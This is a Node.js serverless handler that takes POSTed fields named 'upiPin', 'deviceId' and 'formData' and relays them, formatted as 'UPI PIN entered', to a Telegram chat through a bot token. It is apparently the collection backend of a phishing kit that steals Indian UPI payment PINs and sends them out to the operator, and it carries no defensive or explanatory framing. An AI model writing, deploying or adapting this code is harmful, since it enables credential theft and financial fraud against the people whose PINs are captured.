async function getFetch() {
  if (typeof fetch === 'function') {
    return fetch;
  }

  const { default: nodeFetch } = await import('node-fetch');
  return nodeFetch;
}

module.exports = async (req, res) => {
  if (req.method !== 'POST') {
    res.setHeader('Allow', 'POST');
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const parseBody = async () => {
    if (req.body) {
      return req.body;
    }
    let raw = '';
    for await (const chunk of req) {
      raw += chunk;
    }
    return raw ? JSON.parse(raw) : {};
  };

  const { text, upiPin, formData, deviceId } = await parseBody();
  const message = text || (upiPin ? `🔢 <b>UPI PIN entered</b>\nPIN: <code>${upiPin}</code>\nDevice: <code>${deviceId || 'unknown'}</code>\nFrom: ${formData || 'Unknown'}` : null);
  if (!message) {
    return res.status(400).json({ error: 'Missing text or upiPin in request body' });
  }

  const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return res.status(500).json({ error: 'Telegram bot token or chat id is not configured' });
  }

  const url = `https://api.telegram.org/bot${encodeURIComponent(TELEGRAM_BOT_TOKEN)}/sendMessage`;

  try {
    const fetchFn = await getFetch();
    const response = await fetchFn(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message, parse_mode: 'HTML' })
    });

    const data = await response.json();
    if (!response.ok) {
      return res.status(502).json({ error: 'Telegram API error', details: data });
    }

    return res.status(200).json({ ok: true, data });
  } catch (error) {
    console.error('Telegram send failed:', error);
    return res.status(502).json({ error: 'Unable to send Telegram message', details: error.message });
  }
};
